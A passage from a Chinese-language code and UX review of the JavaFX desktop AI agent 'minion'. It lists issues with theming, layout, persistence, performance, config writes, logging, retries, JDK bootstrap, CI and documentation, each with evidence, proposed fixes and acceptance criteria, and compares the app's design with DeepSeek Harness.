#### C-11 [P2 · L] 主题是硬编码单深色，缺语义色板、字号偏好、亮色/减少动效

**证据**：[theme.css:1-12](../src/resource/theme/theme.css#L1-L12)（注释自陈 JavaFX8 不支持 CSS 变量，色值硬编码）、[theme.css:359-364](../src/resource/theme/theme.css#L359-L364)、[theme.css:758-761](../src/resource/theme/theme.css#L758-L761)、[theme.css:957-1016](../src/resource/theme/theme.css#L957-L1016)、[BlockNodeFactory.java:27-38](../src/main/java/com/minion/gui/chat/BlockNodeFactory.java#L27-L38)、[BlockNodeFactory.java:145-165](../src/main/java/com/minion/gui/chat/BlockNodeFactory.java#L145-L166)、[StatusDot.java](../src/main/java/com/minion/gui/StatusDot.java)。多个字号 9.5–12px 与注释“元信息≥11.5px”不一致；运行呼吸/齿轮等动画无减少动效开关。

**问题与影响**：当前截图（1280/1560/872 三档）视觉统一但完全依赖单一深色高对比审美；长时阅读用户无法选亮色/跟随系统，也无法调大正文/代码字号（高 DPI/老年人/Vision 低用户直接受损）。`Text`/CSS/Java 三处重复十六进制颜色，Markdown 修改一档颜色就要同步代码与样式，容易再次出现内容和样式不一致。DSH 的主题是 `light/dark/system`+正文字号 10–22、代码/终端独立字号+语义 `--dsw-*` token+2px 焦点环+减少动效（`dsh-client-ui-theme/README.zh.md:12,28-34,70-74`）。

**建议动作**：先不追求换肤框架，抽出 Java 侧 `UiPalette`/Theme 常量或 JavaFX looked-up colors，把 `BlockNodeFactory`/`RunningIndicator`/`StatusDot` 的硬编码颜色迁到语义名（bg.base/label.primary/label.tertiary/accent/danger/focus 等）；设置中加字号档位（正文/代码，不缩放整个窗口）与减少动效（停呼吸/旋转/滑动但保留状态色）；再实现深/浅/跟随系统两套调色板。JavaFX8 无法直接用 CSS var/`@media`，用生成 CSS 或运行时内联变量替代，不引入 Web 运行时。

**验收**：每个组件只引用语义色，切换主题无需改组件；正文/代码字号变动即时生效并保存；减少动效下无无限呼吸/旋转；键盘焦点环在所有背景上达到足够对比；Markdown 原风格在深色下保持不回退。

#### C-12 [P2 · M] 固定 286px 侧栏/960px 最小宽/固定 740px 阅读列，没有小窗降级

**证据**：[MainWindow.java:69-70](../src/main/java/com/minion/gui/MainWindow.java#L69-L70)、[MainWindow.java:118-128](../src/main/java/com/minion/gui/MainWindow.java#L118-L128)、[MainWindow.java:166-172](../src/main/java/com/minion/gui/MainWindow.java#L166-L172)、[MainWindow.java:309-324](../src/main/java/com/minion/gui/MainWindow.java#L309-L324)、[SettingsDialog.java:104-109](../src/main/java/com/minion/gui/dialog/SettingsDialog.java#L104-L109)、[EmptyWorkspaceView.java:41-45](../src/main/java/com/minion/gui/EmptyWorkspaceView.java#L41-L45)。

**问题与影响**：窗口最小宽 960、侧栏固定 286，1280×760 时正文/输入约 740 已接近极限；在 1024×600/高缩放 Win7 小屏上，侧栏占近三成，设置固定 870×500 在 1366×768（125%）里已吃满垂直空间。用户不能临时收起侧栏把空间还给代码/长表格，也无法拖阅读列宽度。DSH 把窄视口当一等状态：<768px 侧栏转抽屉并做焦点圈定/回还，普通收起是 56px 轨道，模型文字空间不足降为图标，设置卡片在 <360px 纵排（`dsh-client-ui-sidebar/README.zh.md:32,48-58`；`dsh-client-ui-theme/README.zh.md:30-34`）。

**建议动作**：MVP 增加侧栏折叠按钮/快捷键（56px 图标轨或隐藏；保留会话状态/选中，不丢草稿），窗口窄于阈值默认收起但不改变用户手动偏好；阅读列设可拖上下限或至少 680–880 自适应；设置页在高度/宽度不足时把内部纵向滚动与外层滚动边界算清楚（不能靠禁用缩小）。先做最宽/最窄屏实测截图再改布局，避免破坏当前金色比例侧栏。

**验收**：960×640/1280×760/1920×1080/125% DPI 下无横向截断、按钮重叠、输入区被顶出；折叠侧栏后正文获得空间、再展开恢复；设置的所有控件可触达。

#### C-13 [P2 · S-M] 窗口和侧栏细节：手动最大化跳主屏、拖最大化不还原、透明缩放区抢走滚动条/关闭点击、每分钟重建列表

**证据**：[TitleBar.java:94-109](../src/main/java/com/minion/gui/TitleBar.java#L94-L109)、[TitleBar.java:128-146](../src/main/java/com/minion/gui/TitleBar.java#L128-L146)、[MainWindow.java:130-140](../src/main/java/com/minion/gui/MainWindow.java#L130-L140)、[MainWindow.java:494](../src/main/java/com/minion/gui/MainWindow.java#L494)、[ResizeHelper.java:31-111](../src/main/java/com/minion/gui/ResizeHelper.java#L31-L111)、[SessionListView.java:44-48](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L44-L48)、[SessionListView.java:89-95](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L89-L95)、[SessionListView.java:227-249](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L227-L249)。

**问题与影响**：`toggleMaximize` 一律 `Screen.getPrimary().getVisualBounds()`，副屏窗口点最大化会跳主屏；最大化后拖标题栏只 `setX/Y`，`maxed` 仍 true、`restore` 值过期，再点还原跳回旧位置，用户会误以为窗口“瞬移”。`ResizeHelper.attach` 把 8 个透明 Region 加到内容根之后，位于最上层；右/上边缘与四角覆盖 9px 滚动条、关闭/最大化按钮外缘和标题栏最上 5px，容易拖窗变缩放/点关闭无效。侧栏时间每分钟 `getItems().setAll` 重建全部 cell，重置滚动、悬停操作和键盘选中，也让每 cell 在 FX 线程做两次全量消息拷贝。

**建议动作**：按窗口所在/相交最大面积的屏幕取 workArea，不固定 primary；拖动最大化窗口先退出 max 态并把窗口移到鼠标下再进入普通拖动，最大化状态由窗口属性/操作同步。缩放热区放进根布局四边内侧或把内容根向内留出 band，角区避开按钮；最小尺寸仍保留。侧栏时间只刷新时间 Label（或把行渲染到 500ms 节流），不要 `setAll`；摘要/时间维护为不可变元数据快照，不在 FX 线程拷贝整份 ArrayList。

**验收**：双屏不同 DPI 最大/还原/拖动保持当前屏；标题栏最上缘可拖、滚动条整宽可拖、关闭/最大化可点；列表静置 5 分钟不重置滚动/悬停/键盘焦点；空闲时 FX 线程无周期性整表重建。

#### C-14 [P2 · M] 附件入口与状态不足：只支持文件选择的三张图，拖拽/粘贴截图/缩略图/重试不完整

**证据**：[InputView.java:903-927](../src/main/java/com/minion/gui/input/InputView.java#L903-L927)、[InputView.java:885-901](../src/main/java/com/minion/gui/input/InputView.java#L885-L901)；输入面板只有 `FileChooser` 与图片 chip，无拖拽/剪贴板图片路由、无缩略图或上传进度。DSH 把附件作为有序第一类对象：图片缩略图、名称/大小卡、上传进度、失败重试、移除，切换会话仍保留图片附件引用，拖拽/粘贴文件可作为路径 chip（`dsh-client-ui-conversation/README.zh.md:109-115,155`；`dsh-client-ui-attachment/README.zh.md:30`；`dsh-client-ui-chat/README.zh.md:41-57`）。

**问题与影响**：在 GUI 里贴一张截图问“这个布局为什么错”要保存→文件选择→受 5MB/3 张限制，路径不好找；看不到已选图片缩略图只能看文件名，选错/读盘失败只 toast；发送失败先清 composer（B-04）连附件也没了。文本模型不支持图片时只能整轮失败/自动清图，无发送前告知。

**建议动作**：先做系统剪贴板/拖拽图片→读取并加入附件栏（与服务端上传不同，这里是本地数据 URL），每项显示缩略图、文件名/大小、移除/替换、失败重试；发送中显示进度、接受后才清空；选图/编码移出 FX 线程。发送前检测当前模型能力或让用户明确选择支持视觉的模型；不支持时禁用图片并按模型名给出解释，而不是等服务端 400 后静默移除历史图片。

**验收**：可从剪贴板直接粘截图并发送；一次 3 张上限有即时说明；选图期间窗口不冻结；发送失败附件/文字都在；切会话附件不串（依赖 B-04）；非视觉模型在发送前得到可操作提示。

---

### D. 性能、可观测性与工程化

#### D-01 [P2 · M] 每轮全量重写会话 JSON，图片 base64 内联，重命名在 FX 线程做整份读写

**证据**：[SessionStore.java:24-30](../src/main/java/com/minion/core/storage/SessionStore.java#L24-L30)、[SessionStore.java:41-50](../src/main/java/com/minion/core/storage/SessionStore.java#L41-L50)、[AgentLoop.java:649-654](../src/main/java/com/minion/core/agent/AgentLoop.java#L649-L654)、[AgentLoop.java:727-732](../src/main/java/com/minion/core/agent/AgentLoop.java#L727-L732)、[SessionManager.java:642-645](../src/main/java/com/minion/gui/session/SessionManager.java#L642-L645)、[SessionManager.java:969-976](../src/main/java/com/minion/gui/session/SessionManager.java#L969-L976)、[ImagePart.java:8-16](../src/main/java/com/minion/core/llm/ImagePart.java#L8-L16)、[SessionListView.java:209-217](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L209-L217)。

**问题与影响**：每完成一个工具轮、轮末、提问挂起/回答都会将包含全部消息、推理、工具输出、图片的整个 Session `gson.toJson`，再写整个 JSON；3×5MiB 图片 base64 即约 20M ASCII 字符，长会话多轮累计写量近似 O(n²)，增加 GC 与首字节延迟。重命名对话框回调在 FX 线程同步 `persist`（整份序列化+写盘），图片会话可能明显卡顿；`list()` 为取 preview 把每份完整 JSON（包括图片）读入解析，恢复时又重新 `load` 第二遍，抵消异步恢复的意义。这是旧 P1-1 的完整证据补强。

**建议动作**：最小切分：重命名只更新轻量元数据/把落盘投递到会话专用单写者后台；`SessionStore.list()` 改读独立轻量元数据索引（id/title/createdAt/updatedAt/摘要）或流式 JSON 提取，不加载消息/图片。会话图片改内容寻址独立文件/附件表（JSON 存 hash/相对路径，旧内联兼容读并懒迁移），工具超限大输出继续按现有 dump 文件策略。中期改 JSONL/快照+增量日志，回合结束/退出必写，中途每轮只 append/节流。

**验收**：3 张 5MiB 图 + 100 轮历史的会话保存字节/耗时随轮次增长不再平方；重命名期间 FX 心跳不中断；恢复列表不解析图片；旧会话完整加载；强杀最多丢当前未提交小段而不是整份。

#### D-02 [P2 · S-M] UI 线程同步读图片/全量测量仍在常见热路径

**证据**：[InputView.java:903-927](../src/main/java/com/minion/gui/input/InputView.java#L903-L927)（`FileChooser` 返回后 FX 线程 `Files.readAllBytes`+Base64）；[SessionListView.java:227-249](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L227-L249)（每个 cell 两次 `new ArrayList` 遍历）；[MessageTextArea.java:103-115](../src/main/java/com/minion/gui/chat/MessageTextArea.java#L103-L115)（流式每个 flush 仍累计全文测量）；[ChatView.java:392-395](../src/main/java/com/minion/gui/chat/ChatView.java#L392-L395)。

**问题与影响**：选一张 5MB 图片时 FX 线程同步读取+Base64，会冻结窗口；长会话侧栏 cell 刷新时全量拷贝消息列表并格式化摘要，分钟级重建明显放大；流式最终答案虽然按行增量展平并有自适应窗口（很好的优化），但每次 flush 仍全文 `setText` + 测量，长回复成本随累计长度增长，低端机/大屏 4K 下仍可能卡顿。旧 P1-4 并没有真正达到常数增量。

**建议动作**：图片读取/尺寸校验/编码放后台 executor，完成后回 FX 加 chip，带取消/进度；会话摘要/时间/状态作为会话元数据缓存，仅消息变化时更新对应行，时间 Label 原位刷新；流式渲染进一步做“仅新增块布局/缓存已完成段高度”，至少将大回复按已完成段落分块，避免每次重写整个 TextArea。加可重复性能探针（帧间隔/FX 心跳 p95、保存耗时、加载耗时），不要只看旧文里的单次数据。

**验收**：选 3×5MB 图期间 UI 心跳不断；1000 会话/200 条消息的侧栏分钟刷新无整表停顿；100k 字符流式输出帧间隔 p95 与耗时在回归阈值内。

#### D-03 [P2 · M] 每轮重建 prompt/schema/请求体，每会话独立 OkHttp/看门狗池

**证据**：[AgentLoop.java:701-707](../src/main/java/com/minion/core/agent/AgentLoop.java#L701-L707)、[DeepSeekClient.java:108-139](../src/main/java/com/minion/core/llm/DeepSeekClient.java#L108-L139)、[DeepSeekClient.java:57-72](../src/main/java/com/minion/core/llm/DeepSeekClient.java#L57-L72)、[SessionManager.java:591-600](../src/main/java/com/minion/gui/session/SessionManager.java#L591-L600)、[ModelTurnRunner.java:161-163](../src/main/java/com/minion/core/agent/ModelTurnRunner.java#L161-L163)。

**问题与影响**：每轮 `baseRequest()` 重建 system prompt 列表（含项目说明/技能）并 `addAll` 全部历史；`registry.schemas()` 每次重新调用所有工具 description/schema、构建 JSON；每个请求体重建并重新序列化。每会话一个懒创建 `OkHttpClient`+一个看门狗线程池（线程超时回收），多会话并发会线程/连接池数量随会话增长。旧 P1-2/P1-7 的剩余部分；不是最高优先，但会在长会话、多会话、低端机上放大启动/首 token 延迟。

**建议动作**：在明确失效点之外缓存 system prompt、工具 schema（插件 gate 版本、skills/workspace 更新时失效）；请求体只序列化一次，重试复用同一 JSON 字节/字符串（注意会话 id 不变）。共享 dispatcher/连接池与看门狗调度器（或全局一个调度器），`close()` 只取消本 client 的 calls，不关闭共享池；会话删除只释放引用。压测给出基准后再决定是否值得改，不要为微优化牺牲可变配置热更新。

**验收**：稳态长会话每轮系统消息/工具 schema 构建次数变为缓存命中；多个空闲会话不各自常驻线程；改模型/技能/插件开关下一轮仍生效；请求字节与现协议完全一致。

#### D-04 [P2 · M] 配置写入非原子、失败被吞且调用方仍报成功

**证据**：[Config.java:20-23](../src/main/java/com/minion/core/config/Config.java#L20-L23)、[Config.java:122-142](../src/main/java/com/minion/core/config/Config.java#L122-L142)、[Config.java:146-177](../src/main/java/com/minion/core/config/Config.java#L146-L177)、[WorkspaceManager.java:213-228](../src/main/java/com/minion/core/config/WorkspaceManager.java#L213-L228)、[ModelManager.java:144-159](../src/main/java/com/minion/core/config/ModelManager.java#L144-L159)、[ToolStore.java:111-122](../src/main/java/com/minion/core/tools/plugin/ToolStore.java#L111-L122)、[McpStore.java:46-60](../src/main/java/com/minion/core/mcp/McpStore.java#L46-L60)、[SettingsDialog.java:79-82](../src/main/java/com/minion/gui/dialog/SettingsDialog.java#L79-L82)。

**问题与影响**：`Config.set()` 先改内存再直接 `Files.write`，失败只 `System.err` 且 `void`；`appendWhitelist` 同。`WorkspaceManager.add/update/remove`、`ModelManager` 与 JSON stores 的内存变更后 `save()` 往往吞异常仍返回 true。`Config.props` 是普通 HashMap 却在 UI/FX 与后台并发读写，无同步/可见性。JSON 文件使用固定 `.tmp` + 普通 `Files.move`，无 `ATOMIC_MOVE`/fsync/唯一临时名，双实例或中断会互踩。默认 `javaw` 下错误不可见（见 D-05），用户以为设置/新建工作空间/白名单已生效，重启发现回退或丢模型凭据，甚至会话目录已建但配置无条目。

**建议动作**：抽出共享 `AtomicFileWriter`（先修 A-06 的降级逻辑）与版本化 JSON store：唯一 tmp + fsync + 明确降级的 `ATOMIC_MOVE`；写成功后再提交内存/返回 true，失败返回结构化错误给 UI；Config 用 `ConcurrentHashMap` 或统一锁；外部旧 `config.properties` 缺新键按默认值补齐并保留用户值。对并发双实例至少用进程级锁文件/单实例检测（见 D-07）或明确“最后写入者胜出”边界。

**验收**：目标不可写/磁盘满时 `set/add/update` 明确失败、内存/磁盘仍为旧值、UI 显示失败且不关表单；中断写不产生半截 JSON/永久 tmp；并发保存不互相覆盖；旧外部配置缺新键得到 classpath 默认值。

#### D-05 [P2 · M] 默认隐藏控制台，却没有持久日志、全局异常兜底和可打开的诊断入口

**证据**：[Boot.java:72-82](../src/main/java/com/minion/Boot.java#L72-L82)、[JdkResolver.java:136-151](../src/main/java/com/minion/JdkResolver.java#L136-L151)、[AgentLoop.java:638-640](../src/main/java/com/minion/core/agent/AgentLoop.java#L638-L640)、[MainWindow.java:475-479](../src/main/java/com/minion/gui/MainWindow.java#L475-L479)、[MinionStdioTransport.java:11-12](../src/main/java/com/minion/core/mcp/MinionStdioTransport.java#L11-L12)。源码中仍有 21 处 `System.err/out.println/printStackTrace`，无文件日志。

**问题与影响**：`javaw` 默认隐藏控制台；正常运行时启动装配错误、FX 线程异常、后台保存失败、恢复失败只在不可见 stderr 或没有活动 chatView 时直接消失。`AgentLoop.runTurnBody` 最外层只把 `getMessage()` 发 UI，丢完整堆栈与 cause 链。结果：用户反馈“点了没反应/丢数据/模型异常”时无任何可取证材料；修 A-06/D-04 若不配套日志，失败仍可能变成静默。

**建议动作**：在 `Main` 最早初始化（jarDir 下）有限滚动 sizelog 文件，失败回退 `java.io.tmpdir`；安装默认 `UncaughtExceptionHandler`（主线程/FX 线程/线程池），记录时间、线程、会话/工具上下文与完整堆栈；AgentLoop 把堆栈写日志、UI 发简洁可操作文案。设置“关于/诊断”提供“打开日志目录/复制最近错误/运行环境信息”，默认不收集/上传任何遥测（本地桌面优先）。日志需对数据源密码、Authorization、MCP env、图片/内容做脱敏。

**验收**：注入启动期 NPE、工具线程异常、FX 异常，`javaw` 下都能在日志找到完整堆栈且 UI 显示简短提示；日志目录只读时回退不二次崩溃；用户能在设置页找到并复制诊断路径；敏感字段不出现在日志。

#### D-06 [P2 · S] 长重试间隔固定 5s/30s，无退避、抖动与 Retry-After

**证据**：[RetryPolicy.java:16-34](../src/main/java/com/minion/core/agent/RetryPolicy.java#L16-L34)、[ModelTurnRunner.java:260-325](../src/main/java/com/minion/core/agent/ModelTurnRunner.java#L260-L325)。默认 5 秒/30 秒按类别固定；429 不读 `Retry-After`，多个客户端/多会话同一时刻撞限流会同步重试放大拥堵。

**问题与影响**：瞬时错误重试方向正确且总墙钟 12 分钟已经比很多工具完善，但固定节拍对限流服务不友好；用户可见“约 N 秒后重试”也固定，遇到服务给出 Retry-After 不遵守；没有 jitter 时多个会话同时请求形成 thundering herd。旧 P2-8 仍未变。

**建议动作**：短的指数退避加有界 jitter（上限不超原 12 分钟），429/503 响应头 `Retry-After` 优先并显示实际等待；保留现有分类与零增量闸门/不重试不可恢复错误的语义；重试状态只在 UI 汇总，不把多会话节奏耦合。

**验收**：同错误连续重试间隔带抖动且不超过上限；429 `Retry-After: 17` 等待约 17 秒并显示；总时长仍受 12 分钟上限；已有协议/异常回复测试继续全绿。

#### D-07 [P2 · M] 自举 JDK 探测缺校验，开发机路径与无健康检查的 relaunch 会影响分发

**证据**：[JdkResolver.java:49-65](../src/main/java/com/minion/JdkResolver.java#L49-L65)、[JdkResolver.java:107-129](../src/main/java/com/minion/JdkResolver.java#L107-L129)、[Boot.java:76-87](../src/main/java/com/minion/Boot.java#L76-L87)。`MINION_JAVA` 只 `Files.exists`，默认候选含开发机绝对路径 `D:\javame\jdk1.8`；`start()` 后父进程直接 `System.exit(0)`，子进程立即异常退出无人知晓；无单实例保护。

**问题与影响**：分发给他人后，`MINION_JAVA` 指向无效/无 JavaFX/非 JDK8 路径时仍尝试 `javaw`，双击可能完全无反应；开发机路径不应出现在外部产品候选。已为 JDK8 时也可能无意义 relaunch 一次。两实例同时启动会对同一会话/workspace JSON 进行无锁写（跨进程数据竞争），见 D-04。原文已承认这些风险（旧 P3-5/P3-6），当前仍未闭环。

**建议动作**：去掉硬编码开发机路径；校验显式路径是文件且名称为 java/javaw，短超时运行版本/JavaFX 探针，再决定使用；隐藏启动把子进程 stdout/stderr 重定向到启动日志并做短暂存活确认，非零退出弹 `errorExit` 说明；加本地单实例锁（用户级命名互斥/锁文件）或至少启动时提示已运行并激活已有窗口。

**验收**：表驱动覆盖无路径/目录/非 exe/无 JavaFX/非 JDK8；隐藏启动人为让子进程立即失败时用户看到明确错误和日志路径；双击两次只出现一个主实例或第二个明确提示；从任意 CWD 启动资源定位正确（结合 B-13）。

#### D-08 [P2 · M] 测试/构建缺超时护栏、可复现配置与 CI，部分测试把缺陷当契约

**证据**：[pom.xml:11-15](../pom.xml#L11-L15)、[pom.xml:158-183](../pom.xml#L158-L183)；全源码无 `@Test(timeout=…)`，存在约 28 处 `Thread.sleep`；无 `.github`/CI、无 Maven wrapper、无 enforcer/JaCoCo/spotbugs/checkstyle；`maven-compiler-plugin` 未固定版本，surefire 无限时/UTF-8 配置。反例测试见 B-01/B-10/A-01。

**问题与影响**：`mvn test` 一旦有死锁/等待永远不会失败返回，开发者和 CI 都只能人工强杀；固定 sleep（如 SessionStore 排序、Bash 超时）在低端/繁忙 CI 上会假失败或变慢。换 Maven/机器后编译器版本和编码行为漂移，JDK8/JavaFX 约束靠记忆。更关键的是已有全绿套件对 3 个 P0 缺陷给出“正确”的断言，说明测试缺少真实往返/并发/协议边界视角。

**建议动作**：先为本文 P0 写失败回归（Todo 别名、改名落盘、截断 SSE、草稿隔离、同名工具、MCP 并发、ConfirmGate 隔离）；固定 compiler/surefire 插件版本与 UTF-8，设置 fork 超时/`argLine`；用 `CountDownLatch`/带截止的轮询替代固定 sleep，确保测试数据用显式 createdAt；加 Maven wrapper 与 Java 8 enforcer；最小离线 CI（Windows + JDK8u181/较新 JDK8 + `mvn -B verify`），跑测试/关键 UI 冒烟/体积阈值。

**验收**：故意加永久等待测试在配置时限内失败并输出线程栈；连续 5 次（本机/CI）测试稳定；新机器无需本机预置 Maven 即可构建；any PR 因回归测试失败被拦；JDK 版本不合规在 validate 阶段清晰失败。

#### D-09 [P2 · S-M] README/规范/文档量与事实漂移，旧审查清单仍与现状混在一起

**证据**：[CONVENTIONS.md:7-10](CONVENTIONS.md#L7-L10)（仍写 `cli`、普通工具在 Main 注册）、[CONVENTIONS.md:20](CONVENTIONS.md#L20)（okhttp 3.x，实际 4.12）、[README.md:153](../README.md#L153)（fat jar 约 8MB，当前 36,752,107B）、[README.md:21](../README.md#L21)（mcp.json 首次保存才生成，实际 `McpStore.load` 缺失即写）、[README.md:36-44](../README.md#L36-L44)（无效 workDir 的兜底描述与实现不符，见 B-13）、[CLAUDE.md:17](../CLAUDE.md#L17)（`plugins.shutdown` 实际不存在）、[ARCHITECTURE.md:29](ARCHITECTURE.md#L29)（退出收口归属与实际两处调用不一致）、[pom.xml:173-180](../pom.xml#L173-L180)。另外 docs 下 179 个 Markdown/约 3.8MB，116 specs + 60 plans 无归档索引；旧 `OPTIMIZATION-BACKLOG.md` 还是 2026-10-30 快照。

**问题与影响**：README 49.9KB、189 行但每行动辄数百字，实际是“全量变更日志/规格书”，新用户很难快速找到安装、配置、发送键、工具开关和故障处理；维护者面对 3 个互相矛盾的生命周期/依赖描述需要猜哪份真。读者把旧 P0 当仍存在或把已修项重做，正是本次需要重审的原因。测试/工具/依赖数字无自动生成也很容易继续漂移。

**建议动作**：以本清单为当前基线，旧审查文件顶部加一行“历史快照，当前见 2026-12-26 清单”或将其移入 `docs/archive/reviews/`（保留历史，不改内容）；README 收敛为 ≤约 15KB 的“快速开始/核心概念/配置入口/故障处理/文档导航”，把功能变更日志逐条搬到 `CHANGELOG.md` 或 `docs/releases/`，设计与计划按年份/主题归档索引；修正 CONVENTIONS/ARCHITECTURE/CLAUDE 的旧包名、注册位置、okhttp/产物大小/mcp.json 时点/退出钩子。数字（jar 大小、测试数、class 数）用脚本生成或只放明确日期，避免手写。shade 设置 `createDependencyReducedPom=false`，清理根 GENERATED 残件和未跟踪构建物策略。

**验收**：新读者按 README 5 分钟内可从零启动并使用第一个工具；`rg` 不再命中已删除的 `cli`/okhttp3/plugins.shutdown 旧声明（或明确标为历史）；每篇规范顶部有 last-updated/适用版本；旧审查一眼能看出已归档；`mvn package` 不再在根生成未跟踪的 dependency-reduced-pom.xml。

---

## 3. 对照 DeepSeek Harness 0.3.0-rc.5：哪些经验值得迁移

> DSH 证据均来自本机安装包：`E:\javame\deepseekharness\resources\app.asar\dsh\node_modules\@deepseek-ai\...`，以下用包名/README 相对路径+行号。DSH 文档描述的是该安装版本的能力；实验/可选插件是否在当前 profile 启用未逐一验证，因此这里比较的是可核实的设计机制，不是宣称 minion “缺了 DSH 默认就有的全部功能”。

| 体验方向 | DSH 已证实的机制 | minion 现状 / 差距 | 建议迁移（不照搬实现） | 对应条目 |
|---|---|---|---|---|
| 每会话草稿与提交生命周期 | 每 Session 独立编辑器，文字/引用/附件在切换与刷新后保留；提交显示 sending，Host 接受后才清空草稿与附件，失败保留原稿（`dsh-client-ui-conversation/README.zh.md:109-115,155`） | 全局唯一输入区；切会话串草稿/图片；先清空后发送（B-04） | 先修状态归属和“接受后才清空”，再做持久化草稿；JavaFX TextArea + DraftStore 足够，不必换富文本编辑器 | B-04, C-02 |
| 忙时 Queue / Steer 与 Stop | 运行中 Enter 可按设置 Queue 或 Steer，Ctrl+Enter 用互补模式；QueueDock 可编辑/移除/转插话；有草稿也有独立 Stop；双 Esc 可停且保留队列（`...conversation...:145,149,155,159-161,167`） | 一个按钮变形 SEND/SUPPLEMENT/STOP/ANSWER，有草稿就无 Stop；无队列 | MVP：分离常驻 Stop + Send；把“补充”改成明确的“插话当前轮”或“排队下一轮”。进阶：队列行编辑/移除/插话，停止不清队列与草稿；保留现有防误触 500ms | C-02 |
| 阅读滚动归属 | 用户真实离开底部即停跟；回到底部按钮/新输出提示；切会话恢复锚点；展开/折叠不抢阅读位置；消息折叠在完成后接管但保持可见顶部位置（`dsh-client-ui-chat/README.zh.md:160-194`） | 2 屏容差把用户滚动当“贴底”，流式增长会拉回；没有回到底部（C-04） | 用显式用户意图状态替代阈值猜测；内容增长时保持锚点；加回到底部+新内容计数；切会话保存 follow/位置 | C-04 |
| 会话组织与待处理状态 | 搜索标题/workspace/session id 即时、250ms 防抖查正文；置顶/手动排序/归档+撤销；待审批/计划待审/待答优先于运行/未读；错误红点，完成绿点；运行中归档需列明并确认停止（`dsh-client-ui-workspace/README.zh.md:36-44,58-82`） | 仅时间倒序标题/摘要；无搜索/置顶/归档/未读；删除无确认/撤销；只运行/问答两状态（C-05） | 先做本机会话搜索+状态优先级+撤销；后做置顶/归档过滤；不复制层级工作区树和远程同步 | C-05 |
| 计划/审批的安全交互 | 审批键盘与指针共用一个 pending 请求锁，已撤销请求不能答；Enter/Esc 尊重焦点；可持久化决策只是可选且默认不勾选；风险说明非模态可读（`dsh-client-ui-approval/README.zh.md:21-25`） | ConfirmSheet 场景级吞键，Tab/Space 不可用；默认焦点使 Enter=同意；“批准并记住”范围模糊（C-01、A-01） | 修复键盘可达+焦点；默认更安全（高危优先拒绝）；一次只一个待答，重复/迟到回答丢弃；记住选项明确范围/期限/可撤销，且独立于阻塞锁 | A-01, C-01 |
| 模型与权限靠近输入区、作用域清楚 | 模型按提供方分组、可搜索、键盘可选，当前会话选择从下一请求生效；通用设置只影响新会话；输入区有当前会话权限预设，沙箱与审批绑定（`dsh-client-ui-model-selection/README.zh.md:14-46`；`dsh-client-ui-permission-presets/README.zh.md:12-36`） | 模型 pill 静态、切换在设置深处且全局影响所有会话；权限是全局布尔/文本白名单（C-06/C-07） | 模型 pill 先变可点击选择菜单并明示“全部会话”；再引入“新会话默认 vs 当前会话覆盖”。权限先实现按会话状态和严格模式，再显示为输入区只读胶囊；**没有沙箱就不要给“只读/完全权限”式安全承诺** | A-01, A-02, C-06, C-07 |
| 过程分层与工具卡 | Work details 的精简/标准/详细/完全展开/仅最终答案；整轮过程组折叠且保留所有回复；工具卡按结果/失败/退出码呈现；动作在最新轮常显、历史在悬停/聚焦显示（`dsh-client-ui-chat/README.zh.md:110,123-142`；`dsh-client-ui-tool/README.zh.md:28-58`） | 单卡默认折叠、入参/变更预览/结果分区已很好；没有整轮组/档位/错误码摘要；历史动作基本没有（C-08/C-09） | 保留 minion 工具卡，不在其上重写；增加 TurnSummary 折叠+2–3 档偏好；卡片标题用动词+对象+状态/退出码而不是长参数墙；完成轮提供复制/引用/重试 | C-08, C-09 |
| 代码/文件引用的可操作性 | 有语言围栏渲染、复制/粘性代码头、可点文件路径到文件预览、选中文本 Quote、失败后的继续生成（`dsh-client-ui-chat/README.zh.md:41-57,110`；`...conversation...:66-70,89-97`） | 回答是富文本默认不可选，只有“复制整条/切纯文本”；代码块 Label 无复制/语言；链接是死文字（C-08） | 逐项小步：代码块复制/语言→引用 selection→受限文件链接→继续生成按钮。JavaFX 用按钮/上下文菜单，不引入 Lexical/DOM | C-08 |
| 子代理/后台活动 | 独立的活动/会话面板列出运行中子代理、状态、用量、耗时、取消；任务有层次/所有权，取消给所属 agent 标准完成通知（`dsh-client-ui-jobs/README.zh.md:28-42`；`dsh-client-ui-subagent/README.zh.md:28-52`） | 所有事件挤主线；无活动总览/单独取消（C-10）；TaskTool 成败包装有 bug（B-09） | 先把子代理事件改成结构化生命周期（callId/status/duration），右侧活动抽屉+主流程摘要行；取消结果作为明确失败回传。后台任务系统（持久/跨会话）暂不做 | C-10, B-09 |
| 主题、字号、焦点与响应式 | `light/dark/system`；正文 10–22px、代码/终端独立字号；语义 token；2px 焦点环；减少动效时停 transition；<768px 侧栏转 drawer，桌面折叠 56px 轨道（`dsh-client-ui-theme/README.zh.md:12,28-34,70-74`；`dsh-client-ui-sidebar/README.zh.md:32,48-58`） | 单深色、双处硬编码颜色、字号固定；仅 7 条 :focused；286px 固定侧栏、最小 960（C-11/C-12/C-03） | 先建 Java 侧语义色板/字号档/减动效，后亮暗主题；先做可折叠侧栏（空间不够默认收起）；焦点环用边框不是高斯阴影（现有性能红线：输入大框每次按键重渲染） | C-11, C-12, C-03 |

### 3.1 不建议照搬的部分（保持 minion 的定位）

- **不要换成 DSH 的 Web/React/Lexical/Node 技术栈**：minion 的核心优势是 Win7 + JDK8 + JavaFX + 单个 fat jar 的离线可运行性。DSH 的很多细节依赖 CSS 容器查询、ResizeObserver、DOM scrollend、`:focus-visible` 与插件 HMR，在 JavaFX8 里逐条模仿成本远大于收益。照搬交互原则，用 JavaFX 原生能力表达。
- **不要在确认模型修好前提供“权限预设/完全访问”视觉承诺**：DSH 的预设背后有执行器沙箱/宿主授权；minion 的 Bash 是同一用户全权进程，MCP/SSH 也只是代理。先把默认严格与实际边界做好，再把它做成标签。
- **不要先做 Goal 自动续行、Schedule、插件市场、跨设备/远程会话、Fork/共享**：它们价值高但会显著增加状态机、安全与测试成本。DSH 自己对 Goal 重启后自动续行也要显式恢复、空轮有上限；minion 目前的会话模型（单机 JSON、无持久任务归属/事件账本）还没准备好承接。先完成本清单 A/B + C 的 MVP，再考虑作为独立设计文档。
- **不要追求 DSH 的全部工具/过程展示模式**：minion 的输入块、工具参数/diff/结果、提问置底、最终 Markdown 排版已经是贴合自身用户的差异化体验；保留它，补“更少信息密度档位”和可操作动作即可。
